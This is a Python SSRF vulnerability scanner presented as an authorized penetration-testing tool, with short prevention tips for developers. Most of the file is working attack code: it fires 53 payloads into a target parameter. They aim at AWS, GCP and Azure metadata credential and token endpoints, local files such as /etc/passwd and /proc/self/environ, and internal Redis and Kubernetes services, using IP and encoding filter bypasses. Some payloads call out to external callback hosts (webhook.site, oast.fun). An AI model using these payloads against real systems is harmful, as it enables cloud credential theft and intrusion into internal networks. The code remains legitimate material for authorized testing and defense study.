#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║           SSRF Scanner - Server-Side Request Forgery         ║
║                 Security Research Tool v2.0                  ║
║          For authorized penetration testing ONLY             ║
╚══════════════════════════════════════════════════════════════╝

Author      : Security Research Tool
Description : A professional-grade SSRF vulnerability scanner
              with confidence scoring and false-positive filtering.
License     : MIT (Educational/Research Use Only)

ETHICAL USAGE WARNING:
  Use this tool ONLY on systems you own or have WRITTEN permission
  to test. Unauthorized use is illegal and unethical.

PREVENTION TIPS (for developers):
  1. Use an allowlist of permitted URLs/domains — never a blocklist.
  2. Disable unnecessary URL schemes (file://, gopher://, dict://).
  3. Resolve the IP of the destination URL and reject private ranges.
  4. Never expose raw server responses from outbound requests to users.
  5. Use firewalls to block outbound app traffic to 169.254.0.0/16.

v2.0 IMPROVEMENTS OVER v1.0:
  - Confidence scoring system (CONFIRMED / LIKELY / INFO) per finding
  - Error-body filter: ignores stack-trace responses that leak the
    payload URL as a keyword (the #1 source of false positives)
  - Keyword matching ONLY on real HTTP 200 clean responses
  - 3-sample averaged baseline for stable time anomaly detection
  - Minimum response size threshold (< 350 bytes = error, skip)
  - Response fingerprinting for deduplication across payloads
  - Separate severity tiers in terminal output and saved reports
"""

import argparse
import hashlib
import json
import sys
import time
import urllib.parse
from datetime import datetime

try:
    import requests
    from requests.exceptions import RequestException
except ImportError:
    print("[ERROR] 'requests' not installed. Run: pip install requests")
    sys.exit(1)

try:
    from colorama import Fore, Back, Style, init as colorama_init
    colorama_init(autoreset=True)
except ImportError:
    print("[ERROR] 'colorama' not installed. Run: pip install colorama")
    sys.exit(1)

try:
    from tqdm import tqdm
except ImportError:
    print("[ERROR] 'tqdm' not installed. Run: pip install tqdm")
    sys.exit(1)


VERSION = "2.0.0"

# ─────────────────────────────────────────────
#  FALSE-POSITIVE FILTER: Error body patterns
#
#  When the vulnerable server tries to fetch a payload URL but the
#  connection fails, it often returns its own Python/requests stack
#  trace — which contains strings like '169.254', 'localhost', 'iam'
#  from the URL itself. v1.0 flagged these as keyword hits.
#  Any response containing these patterns is treated as an error,
#  NOT a real SSRF hit, and is penalised in scoring.
# ─────────────────────────────────────────────

ERROR_BODY_PATTERNS = [
    "max retries exceeded",
    "newconnectionerror",
    "connectionrefusederror",
    "connecttimeouterror",
    "no connection adapters were found",
    "failed to establish a new connection",
    "connection timed out",
    "nodename nor servname provided",
    "name or service not known",
    "network is unreachable",
    "errno 111",
    "errno 110",
    "errno 113",
    "httpsconnectionpool",
    "httpconnectionpool",
    "remote end closed connection",
    "traceback (most recent call last)",
    "werkzeug.exceptions",
    "internal server error",
]

# ─────────────────────────────────────────────
#  KEYWORD LISTS
#
#  STRONG: highly specific — only appear in actual metadata/system
#          responses, not in error messages or generic pages.
#  WEAK:   generic terms — only scored when combined with HTTP 200
#          + clean (non-error) body + size anomaly.
# ─────────────────────────────────────────────

STRONG_KEYWORDS = [
    "ami-id", "ami-launch-index", "ami-manifest-path",
    "instance-id", "instance-type",
    "local-ipv4", "local-hostname", "public-ipv4", "public-hostname",
    "security-credentials", "iam/security-credentials",
    "placement/availability-zone",
    "computemetadata", "numeric-project-id",
    "instance/service-accounts",
    "subscriptionid", "resourcegroupname", "vmid", "osprofile",
    "root:x:0:0", "/bin/bash", "/bin/sh",
    "redis_version", "used_memory_human",
    "kubernetes.io",
]

WEAK_KEYWORDS = [
    "metadata", "amazon", "aws", "ec2", "google", "gcp", "azure",
    "instance", "hostname", "placement", "secret", "password", "token",
    "api_key", "private_key", "access_key", "authorization",
    "internal", "intranet",
]

# Responses smaller than this are almost always error messages
MIN_MEANINGFUL_SIZE = 350

# ─────────────────────────────────────────────
#  SEVERITY TIERS
#
#  Score → Severity mapping
#    CONFIRMED  ≥ 6 pts  Multiple strong signals; very likely real
#    LIKELY     3–5 pts  Some evidence; manual review recommended
#    INFO       1–2 pts  Weak signal; probable false positive
#    (dropped)  ≤ 0 pts  Not reported
#
#  Scoring rules (applied in test_payload):
#    +4  HTTP 200 with non-error body
#    +3  Strong keyword in clean 200 response
#    +2  Size anomaly on 200 response (>1.5× baseline & >350B)
#    +2  Weak keyword in clean 200 response
#    +1  Time anomaly (>2.5× baseline or >3s)
#    −3  Non-200 status code
#    −2  Error body detected
# ─────────────────────────────────────────────

SEVERITY_CONFIRMED = "CONFIRMED"
SEVERITY_LIKELY    = "LIKELY"
SEVERITY_INFO      = "INFO"


def score_to_severity(score):
    if score >= 6:
        return SEVERITY_CONFIRMED
    if score >= 3:
        return SEVERITY_LIKELY
    if score >= 1:
        return SEVERITY_INFO
    return None


# ─────────────────────────────────────────────
#  PAYLOADS  (53 total)
# ─────────────────────────────────────────────

SSRF_PAYLOADS = [
    # ── Classic loopback ──────────────────────────────────────────────
    ("Classic",         "http://127.0.0.1"),
    ("Classic",         "http://127.0.0.1:80"),
    ("Classic",         "http://127.0.0.1:8080"),
    ("Classic",         "http://127.0.0.1:8443"),
    ("Classic",         "http://localhost"),
    ("Classic",         "http://localhost:80"),
    ("Classic",         "http://localhost:8080"),
    ("Classic",         "http://0.0.0.0"),
    # ── IPv6 ──────────────────────────────────────────────────────────
    ("IPv6",            "http://[::1]"),
    ("IPv6",            "http://[::ffff:127.0.0.1]"),
    ("IPv6",            "http://[0000::1]"),
    # ── AWS IMDSv1 ────────────────────────────────────────────────────
    ("AWS",             "http://169.254.169.254/"),
    ("AWS",             "http://169.254.169.254/latest/meta-data/"),
    ("AWS",             "http://169.254.169.254/latest/meta-data/iam/"),
    ("AWS",             "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
    ("AWS",             "http://169.254.169.254/latest/user-data/"),
    ("AWS",             "http://169.254.169.254/latest/dynamic/instance-identity/document"),
    ("AWS",             "http://169.254.169.254/latest/meta-data/hostname"),
    ("AWS",             "http://169.254.169.254/latest/meta-data/local-ipv4"),
    # ── GCP ───────────────────────────────────────────────────────────
    ("GCP",             "http://metadata.google.internal/computeMetadata/v1/"),
    ("GCP",             "http://169.254.169.254/computeMetadata/v1/"),
    ("GCP",             "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"),
    ("GCP",             "http://metadata.google.internal/computeMetadata/v1/project/project-id"),
    # ── Azure ─────────────────────────────────────────────────────────
    ("Azure",           "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("Azure",           "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"),
    # ── DigitalOcean ──────────────────────────────────────────────────
    ("DigitalOcean",    "http://169.254.169.254/metadata/v1.json"),
    ("DigitalOcean",    "http://169.254.169.254/metadata/v1/id"),
    # ── Internal networks ─────────────────────────────────────────────
    ("Internal",        "http://192.168.0.1"),
    ("Internal",        "http://192.168.1.1"),
    ("Internal",        "http://10.0.0.1"),
    ("Internal",        "http://10.0.0.254"),
    ("Internal",        "http://172.16.0.1"),
    ("Internal",        "http://172.31.255.254"),
    # ── IP representation bypasses ────────────────────────────────────
    ("Bypass-Decimal",  "http://2130706433"),
    ("Bypass-Octal",    "http://0177.0.0.1"),
    ("Bypass-Hex",      "http://0x7f000001"),
    ("Bypass-Short",    "http://127.1"),
    ("Bypass-Short",    "http://127.0.1"),
    # ── URL encoding bypasses ─────────────────────────────────────────
    ("Bypass-Encoded",  "http://%31%32%37%2e%30%2e%30%2e%31"),
    ("Bypass-Encoded",  "http://127.0.0.1%00"),
    # ── Alternative protocols ─────────────────────────────────────────
    ("Protocol-file",   "file:///etc/passwd"),
    ("Protocol-file",   "file:///etc/hosts"),
    ("Protocol-file",   "file:///proc/self/environ"),
    ("Protocol-file",   "file:///windows/win.ini"),
    ("Protocol-dict",   "dict://127.0.0.1:6379/info"),
    ("Protocol-gopher", "gopher://127.0.0.1:9200/_cat/indices"),
    ("Protocol-sftp",   "sftp://127.0.0.1:22"),
    # ── @ / # / backslash tricks ──────────────────────────────────────
    ("Bypass-@",        "http://attacker.com@127.0.0.1"),
    ("Bypass-#",        "http://127.0.0.1#attacker.com"),
    ("Bypass-Bslash",   "http://127.0.0.1\\@attacker.com"),
    # ── DNS rebinding ─────────────────────────────────────────────────
    # ("DNS-Rebind",      "http://localtest.me"),
    # ("DNS-Rebind",      "http://customer1.app.localhost.my.company.127.0.0.1.nip.io"),
    # ("DNS-Rebind",      "http://spoofed.burpcollaborator.net"),

    # ── Blind SSRF / OOB using Webhook.site ──────────────────────────
    ("Blind-OOB",       "https://webhook.site/9f1e42bb-6744-4f59-930f-c66c06eb076c"),   # ← Paste your URL here
    # ("Blind-OOB",       "https://webhook.site/9f1e42bb-6744-4f59-930f-c66c06eb076c"),
    ("Blind-OOB1",       "https://dxytljgftlzveoydfgvbn7k2kow7uoq1q.oast.fun"),
    # ("Blind-OOB",       "https://webhook.site/9f1e42bb-6744-4f59-930f-c66c06eb076c"),
    # ── Kubernetes ───────────────────────────────────────────────────
    ("Kubernetes",      "http://kubernetes.default"),
    ("Kubernetes",      "http://kubernetes.default.svc"),
    ("Kubernetes",      "http://kubernetes.default.svc.cluster.local"),
    ("Kubernetes",      "http://10.96.0.1/api/v1/namespaces"),
]


# ─────────────────────────────────────────────
#  HELPERS
# ─────────────────────────────────────────────

def is_error_body(body_lower):
    """Return True if the body is a server-side error/stack trace."""
    return any(p in body_lower for p in ERROR_BODY_PATTERNS)


def response_fingerprint(body, status_code):
    """MD5-based fingerprint of (status, first 512 chars of body)."""
    key = f"{status_code}::{body[:512]}"
    return hashlib.md5(key.encode()).hexdigest()[:10]


def severity_color(sev):
    return {SEVERITY_CONFIRMED: Fore.RED,
            SEVERITY_LIKELY: Fore.YELLOW,
            SEVERITY_INFO: Fore.CYAN}.get(sev, Fore.WHITE)


def severity_badge(sev):
    bg = {SEVERITY_CONFIRMED: Back.RED,
          SEVERITY_LIKELY: Back.YELLOW,
          SEVERITY_INFO: Back.CYAN}.get(sev, Back.WHITE)
    fg = Fore.WHITE if sev in (SEVERITY_CONFIRMED, SEVERITY_INFO) else Fore.BLACK
    return f"{bg}{fg} {sev} {Style.RESET_ALL}"


def print_banner():
    print(f"""
{Fore.RED}{'═' * 65}
{Fore.RED}   ███████╗███████╗██████╗ ███████╗    ███████╗ ██████╗ █████╗ ███╗   ██╗
{Fore.RED}   ██╔════╝██╔════╝██╔══██╗██╔════╝    ██╔════╝██╔════╝██╔══██╗████╗  ██║
{Fore.RED}   ███████╗███████╗██████╔╝█████╗      ███████╗██║     ███████║██╔██╗ ██║
{Fore.RED}   ╚════██║╚════██║██╔══██╗██╔══╝      ╚════██║██║     ██╔══██║██║╚██╗██║
{Fore.RED}   ███████║███████║██║  ██║██║         ███████║╚██████╗██║  ██║██║ ╚████║
{Fore.RED}   ╚══════╝╚══════╝╚═╝  ╚═╝╚═╝         ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{Fore.YELLOW}{'═' * 65}
{Fore.CYAN}   SSRF Scanner  v{VERSION}  |  Confidence-scored detection engine
{Fore.YELLOW}{'═' * 65}
{Fore.RED}   ⚠  ETHICAL WARNING: Authorized testing only. Misuse is illegal.
{Fore.YELLOW}{'═' * 65}{Style.RESET_ALL}
""")


# ─────────────────────────────────────────────
#  LOGGER
# ─────────────────────────────────────────────

class ScanLogger:
    def __init__(self, report_file="ssrf_report.txt", json_file="ssrf_log.json"):
        self.report_file  = report_file
        self.json_file    = json_file
        self.findings     = []
        self.tested_count = 0
        self.start_time   = datetime.now()
        with open(self.report_file, "w", encoding="utf-8") as f:
            f.write(f"SSRF SCAN REPORT  (v{VERSION})\n")
            f.write(f"Generated : {self.start_time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 65 + "\n\n")

    def log_finding(self, f):
        with open(self.report_file, "a", encoding="utf-8") as fh:
            fh.write(f"[{f['severity']}]  {f['payload']}\n")
            fh.write(f"  Category   : {f['category']}\n")
            fh.write(f"  Score      : {f['score']} pts\n")
            fh.write(f"  Signals    : {f['reason']}\n")
            fh.write(f"  HTTP       : {f['status_code']}  Size: {f['response_size']}B  Time: {f['response_time']:.2f}s\n")
            fh.write(f"  Fingerprint: {f['fingerprint']}\n")
            if f.get("strong_keywords"):
                fh.write(f"  Strong KW  : {', '.join(f['strong_keywords'])}\n")
            if f.get("weak_keywords"):
                fh.write(f"  Weak KW    : {', '.join(f['weak_keywords'])}\n")
            if f.get("duplicate_of"):
                fh.write(f"  Duplicate  : same response as '{f['duplicate_of']}'\n")
            fh.write("-" * 65 + "\n")

    def save_json(self, url, param):
        out = {
            "scanner_version": VERSION,
            "target_url"     : url,
            "parameter"      : param,
            "start_time"     : self.start_time.isoformat(),
            "end_time"       : datetime.now().isoformat(),
            "total_tested"   : self.tested_count,
            "confirmed"      : sum(1 for f in self.findings if f["severity"] == SEVERITY_CONFIRMED),
            "likely"         : sum(1 for f in self.findings if f["severity"] == SEVERITY_LIKELY),
            "info"           : sum(1 for f in self.findings if f["severity"] == SEVERITY_INFO),
            "findings"       : self.findings,
        }
        with open(self.json_file, "w", encoding="utf-8") as fh:
            json.dump(out, fh, indent=4)

    def write_summary(self, url, param):
        dur  = (datetime.now() - self.start_time).total_seconds()
        conf = sum(1 for f in self.findings if f["severity"] == SEVERITY_CONFIRMED)
        like = sum(1 for f in self.findings if f["severity"] == SEVERITY_LIKELY)
        info = sum(1 for f in self.findings if f["severity"] == SEVERITY_INFO)
        with open(self.report_file, "a", encoding="utf-8") as fh:
            fh.write("\n" + "=" * 65 + "\nSCAN SUMMARY\n" + "=" * 65 + "\n")
            fh.write(f"Target     : {url}\nParameter  : {param}\n")
            fh.write(f"Tested     : {self.tested_count}\n")
            fh.write(f"CONFIRMED  : {conf}\nLIKELY     : {like}\nINFO       : {info}\n")
            fh.write(f"Duration   : {dur:.2f}s\n")


# ─────────────────────────────────────────────
#  CORE: Build request params
# ─────────────────────────────────────────────

def build_request_params(target_url, parameter, payload, method, headers, cookies):
    params = {"headers": headers, "cookies": cookies, "allow_redirects": False}
    if method.upper() == "GET":
        safe_chars      = ":/?#[]@!$&'()*+,;="
        sep             = "&" if "?" in target_url else "?"
        enc_param       = urllib.parse.quote(parameter)
        enc_payload     = urllib.parse.quote(payload, safe=safe_chars)
        params["url"]   = f"{target_url}{sep}{enc_param}={enc_payload}"
    else:
        params["url"]  = target_url
        params["data"] = {parameter: payload}
    return params


# ─────────────────────────────────────────────
#  CORE: 3-sample baseline
# ─────────────────────────────────────────────

def get_baseline(session, target_url, parameter, method, headers, cookies, timeout):
    """
    Fire 3 requests with a benign URL and return:
      (avg_time, avg_size, baseline_fingerprint)

    Three samples give a more stable baseline than one, significantly
    reducing false positives from time-anomaly detection on noisy
    network connections.
    """
    print(f"\n{Fore.CYAN}[*] Establishing baseline (3 samples)...{Style.RESET_ALL}")
    times, sizes = [], []
    fp = ""
    for i in range(3):
        rp = build_request_params(
            target_url, parameter, "https://www.example.com",
            method, headers, cookies
        )
        rp["timeout"] = timeout
        try:
            t0   = time.time()
            resp = session.get(**rp) if method.upper() == "GET" else session.post(**rp)
            times.append(time.time() - t0)
            sizes.append(len(resp.content))
            if i == 0:
                fp = response_fingerprint(resp.text, resp.status_code)
        except RequestException as e:
            print(f"{Fore.YELLOW}  [!] Sample {i+1} failed: {e}{Style.RESET_ALL}")

    if not times:
        print(f"{Fore.YELLOW}[!] Baseline failed — anomaly detection disabled.{Style.RESET_ALL}")
        return 0.0, 0, ""

    avg_t = sum(times) / len(times)
    avg_s = int(sum(sizes) / len(sizes))
    print(f"{Fore.CYAN}[*] Baseline: {avg_t:.2f}s avg | {avg_s}B avg | {len(times)}/3 OK{Style.RESET_ALL}")
    return avg_t, avg_s, fp


# ─────────────────────────────────────────────
#  CORE: Confidence-scored payload tester
# ─────────────────────────────────────────────

def test_payload(
    session, target_url, parameter, category, payload,
    method, headers, cookies, timeout,
    baseline_time, baseline_size, baseline_fp, seen_fingerprints
):
    """
    Test a single payload and return a finding dict, or None.

    The key insight driving the improved detection:

    v1.0 PROBLEM:
      The vulnerable Flask app couldn't reach 169.254.169.254, so it
      returned a Python requests exception string like:
        "HTTPConnectionPool(host='169.254.169.254'...): Max retries exceeded"
      This body CONTAINS '169.254', 'iam', 'security-credentials' etc.
      because those strings appear in the URL within the error message.
      v1.0 matched these as keyword hits → mass false positives.

    v2.0 FIX:
      Step 1 — Detect error bodies via ERROR_BODY_PATTERNS.
      Step 2 — Penalise error bodies (−2 pts) AND non-200 (−3 pts).
      Step 3 — Only award keyword points on clean HTTP 200 responses.
      Step 4 — Require ≥1 pt to report anything, ≥6 for CONFIRMED.
      Result — connection-failure responses score ≤ 0 and are dropped.
    """
    rp = build_request_params(target_url, parameter, payload, method, headers, cookies)
    rp["timeout"] = timeout

    try:
        t0   = time.time()
        resp = session.get(**rp) if method.upper() == "GET" else session.post(**rp)
        elapsed = time.time() - t0
    except RequestException:
        return None   # Hard network failure; not reportable

    body       = resp.text
    body_lower = body.lower()
    resp_size  = len(resp.content)

    # ── Baseline identity check ───────────────────────────────────────
    fp = response_fingerprint(body, resp.status_code)
    if fp == baseline_fp:
        return None   # Identical to benign baseline — definitely not a hit

    # ── Determine if body is just an error/traceback ──────────────────
    body_err = is_error_body(body_lower)

    # ── Confidence scoring ────────────────────────────────────────────
    score   = 0
    signals = []

    # +4: clean HTTP 200 (real content fetched)
    if resp.status_code == 200 and not body_err:
        score += 4
        signals.append("HTTP 200 with real content")
    # -3: non-200 means the server reported an error
    if resp.status_code != 200:
        score -= 3
        signals.append(f"Non-200 status ({resp.status_code})")
    # -2: error body detected (stack trace leaking payload URL)
    if body_err:
        score -= 2
        signals.append("Error/exception body (FP filtered)")

    # +3: strong keyword — only meaningful on clean 200
    strong_hits = []
    if resp.status_code == 200 and not body_err:
        strong_hits = [kw for kw in STRONG_KEYWORDS if kw in body_lower]
        if strong_hits:
            score += 3
            signals.append(f"Strong keyword(s): {strong_hits}")

    # +2: response substantially larger than baseline (real data)
    if (resp.status_code == 200 and not body_err
            and baseline_size > 0
            and resp_size > baseline_size * 1.5
            and resp_size > MIN_MEANINGFUL_SIZE):
        score += 2
        signals.append(f"Size anomaly: {resp_size}B vs {baseline_size}B baseline")

    # +2: weak keyword — only on clean 200 responses
    weak_hits = []
    if resp.status_code == 200 and not body_err:
        weak_hits = [kw for kw in WEAK_KEYWORDS if kw in body_lower]
        if weak_hits:
            score += 2
            signals.append(f"Weak keyword(s): {weak_hits}")

    # +1: time anomaly — weakest signal, needs other points to matter
    thresh = max(baseline_time * 2.5, 3.0) if baseline_time else 5.0
    if elapsed > thresh:
        score += 1
        signals.append(f"Time anomaly: {elapsed:.2f}s vs {baseline_time:.2f}s baseline")

    # ── Severity gate ─────────────────────────────────────────────────
    severity = score_to_severity(score)
    if severity is None:
        return None   # Scored ≤ 0; discard completely

    # ── Deduplication ─────────────────────────────────────────────────
    # If we've already seen this exact response body, mark as duplicate
    # and downgrade severity (it adds no new information)
    dup_of = None
    if fp in seen_fingerprints:
        dup_of = seen_fingerprints[fp]
        severity = (SEVERITY_LIKELY    if severity == SEVERITY_CONFIRMED
                    else SEVERITY_INFO if severity == SEVERITY_LIKELY
                    else None)
        if severity is None:
            return None
    else:
        seen_fingerprints[fp] = payload

    return {
        "payload"        : payload,
        "category"       : category,
        "severity"       : severity,
        "score"          : score,
        "reason"         : " | ".join(signals),
        "status_code"    : resp.status_code,
        "response_size"  : resp_size,
        "response_time"  : elapsed,
        "strong_keywords": strong_hits,
        "weak_keywords"  : weak_hits,
        "fingerprint"    : fp,
        "duplicate_of"   : dup_of,
        "timestamp"      : datetime.now().isoformat(),
        "snippet"        : body[:300].strip(),
    }


# ─────────────────────────────────────────────
#  TERMINAL OUTPUT: one finding
# ─────────────────────────────────────────────

def print_finding(f):
    sev   = f["severity"]
    color = severity_color(sev)
    dup   = f" {Fore.WHITE}(duplicate response){Style.RESET_ALL}" if f.get("duplicate_of") else ""
    tqdm.write(
        f"\n{severity_badge(sev)} {color}[{f['category']}]{Style.RESET_ALL} "
        f"{Fore.YELLOW}{f['payload']}{Style.RESET_ALL}{dup}"
    )
    tqdm.write(f"  {Fore.CYAN}Signals   :{Style.RESET_ALL} {f['reason']}")
    tqdm.write(
        f"  {Fore.CYAN}Score     :{Style.RESET_ALL} {color}{f['score']} pts{Style.RESET_ALL}  "
        f"{Fore.CYAN}HTTP:{Style.RESET_ALL} {f['status_code']}  "
        f"{Fore.CYAN}Size:{Style.RESET_ALL} {f['response_size']}B  "
        f"{Fore.CYAN}Time:{Style.RESET_ALL} {f['response_time']:.2f}s"
    )
    if f["strong_keywords"]:
        tqdm.write(f"  {Fore.CYAN}Strong KW :{Style.RESET_ALL} {Fore.RED}{', '.join(f['strong_keywords'])}{Style.RESET_ALL}")
    if f["weak_keywords"]:
        tqdm.write(f"  {Fore.CYAN}Weak KW   :{Style.RESET_ALL} {Fore.YELLOW}{', '.join(f['weak_keywords'])}{Style.RESET_ALL}")
    if f["snippet"] and f["status_code"] == 200:
        tqdm.write(f"  {Fore.CYAN}Snippet   :{Style.RESET_ALL} {f['snippet'][:120]}...")
    tqdm.write("")


# ─────────────────────────────────────────────
#  MAIN SCAN ORCHESTRATOR
# ─────────────────────────────────────────────

def run_scan(args):
    print_banner()

    headers = {"User-Agent": f"SSRF-Scanner/{VERSION} (Security Research)"}
    if args.headers:
        for h in args.headers:
            if ":" in h:
                k, v = h.split(":", 1)
                headers[k.strip()] = v.strip()

    cookies = {}
    if args.cookies:
        for c in args.cookies:
            if "=" in c:
                k, v = c.split("=", 1)
                cookies[k.strip()] = v.strip()

    session = requests.Session()
    session.verify = False
    requests.packages.urllib3.disable_warnings()

    logger = ScanLogger(
        report_file=args.output or "ssrf_report.txt",
        json_file=args.json_output or "ssrf_log.json",
    )

    baseline_time, baseline_size, baseline_fp = get_baseline(
        session, args.url, args.param,
        args.method, headers, cookies, args.timeout
    )

    print(f"\n{Fore.YELLOW}{'─' * 65}")
    print(f"  Target    : {args.url}")
    print(f"  Parameter : {args.param}  |  Method: {args.method.upper()}")
    print(f"  Payloads  : {len(SSRF_PAYLOADS)}  |  Timeout: {args.timeout}s  |  Delay: {args.delay}s")
    print(f"  Severity  : CONFIRMED(≥6pts) / LIKELY(3-5pts) / INFO(1-2pts)")
    print(f"{'─' * 65}{Style.RESET_ALL}\n")

    seen_fingerprints = {}
    all_findings      = []

    with tqdm(
        SSRF_PAYLOADS,
        desc=f"{Fore.BLUE}Scanning{Style.RESET_ALL}",
        unit="payload",
        ncols=80,
        bar_format="{l_bar}{bar}| {n_fmt}/{total_fmt} [{elapsed}]",
    ) as pbar:
        for category, payload in pbar:
            pbar.set_postfix_str(f"{category[:16]:<16}")
            logger.tested_count += 1

            finding = test_payload(
                session, args.url, args.param, category, payload,
                args.method, headers, cookies, args.timeout,
                baseline_time, baseline_size, baseline_fp, seen_fingerprints
            )

            if finding:
                all_findings.append(finding)
                logger.findings.append(finding)
                logger.log_finding(finding)
                print_finding(finding)

            if args.delay > 0:
                time.sleep(args.delay)

    logger.write_summary(args.url, args.param)
    logger.save_json(args.url, args.param)

    confirmed = [f for f in all_findings if f["severity"] == SEVERITY_CONFIRMED]
    likely    = [f for f in all_findings if f["severity"] == SEVERITY_LIKELY]
    info      = [f for f in all_findings if f["severity"] == SEVERITY_INFO]

    print(f"\n{Fore.YELLOW}{'═' * 65}")
    print(f"  SCAN COMPLETE  —  {logger.tested_count} payloads tested")
    print(f"{'═' * 65}{Style.RESET_ALL}")
    print(f"  {Fore.RED}CONFIRMED{Style.RESET_ALL} : {Fore.RED}{len(confirmed)}{Style.RESET_ALL}  (≥6 pts — investigate immediately)")
    print(f"  {Fore.YELLOW}LIKELY{Style.RESET_ALL}    : {Fore.YELLOW}{len(likely)}{Style.RESET_ALL}  (3–5 pts — manual review recommended)")
    print(f"  {Fore.CYAN}INFO{Style.RESET_ALL}      : {Fore.CYAN}{len(info)}{Style.RESET_ALL}  (1–2 pts — probable false positive)")

    if confirmed:
        print(f"\n  {Fore.RED}⚠  High-confidence SSRF findings:{Style.RESET_ALL}")
        for f in confirmed:
            dup = " (dup)" if f.get("duplicate_of") else ""
            print(f"     → {f['payload']}{dup}")

    print(f"\n  {Fore.CYAN}Reports:{Style.RESET_ALL}")
    print(f"    • {args.output or 'ssrf_report.txt'}")
    print(f"    • {args.json_output or 'ssrf_log.json'}")
    print(f"\n  {Fore.YELLOW}[TIP] Blind SSRF: replace DNS payloads with your")
    print(f"        Burp Collaborator / Interactsh URL for OOB detection.{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}{'═' * 65}{Style.RESET_ALL}\n")


# ─────────────────────────────────────────────
#  CLI
# ─────────────────────────────────────────────

def build_arg_parser():
    parser = argparse.ArgumentParser(
        prog="ssrf_scanner.py",
        description=(
            f"SSRF Scanner v{VERSION} — confidence-scored, false-positive reduced.\n"
            "For authorized security testing ONLY."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Severity legend:
  CONFIRMED  ≥6 pts  — HTTP 200 + keywords + size anomaly
  LIKELY     3-5 pts — some evidence; investigate further
  INFO       1-2 pts — weak signal; likely false positive

Examples:
  python ssrf_scanner.py -u "http://localhost:5000/fetch" -p url
  python ssrf_scanner.py -u "http://target.com/api/load" -p dest -m POST --delay 2
  python ssrf_scanner.py -u "http://target.com/proxy" -p image \\
      -H "Authorization: Bearer TOKEN" -c "session=abc123" --timeout 10
        """,
    )
    parser.add_argument("-u", "--url",         required=True,  help="Target URL")
    parser.add_argument("-p", "--param",       required=True,  help="Vulnerable parameter name")
    parser.add_argument("-m", "--method",      default="GET",  choices=["GET", "POST"])
    parser.add_argument("-H", "--headers",     metavar="HEADER", action="append",
                        help="Custom header 'Key: Value' (repeatable)")
    parser.add_argument("-c", "--cookies",     metavar="COOKIE", action="append",
                        help="Cookie 'name=value' (repeatable)")
    parser.add_argument("-t", "--timeout",     type=int,   default=8)
    parser.add_argument("--delay",             type=float, default=0)
    parser.add_argument("-o", "--output",      default="ssrf_report.txt")
    parser.add_argument("--json-output",       default="ssrf_log.json")
    parser.add_argument("-v", "--version",     action="version", version=f"SSRF Scanner v{VERSION}")
    return parser


def main():
    parser = build_arg_parser()
    args   = parser.parse_args()
    try:
        run_scan(args)
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Interrupted by user.{Style.RESET_ALL}\n")
        sys.exit(0)


if __name__ == "__main__":
    main()
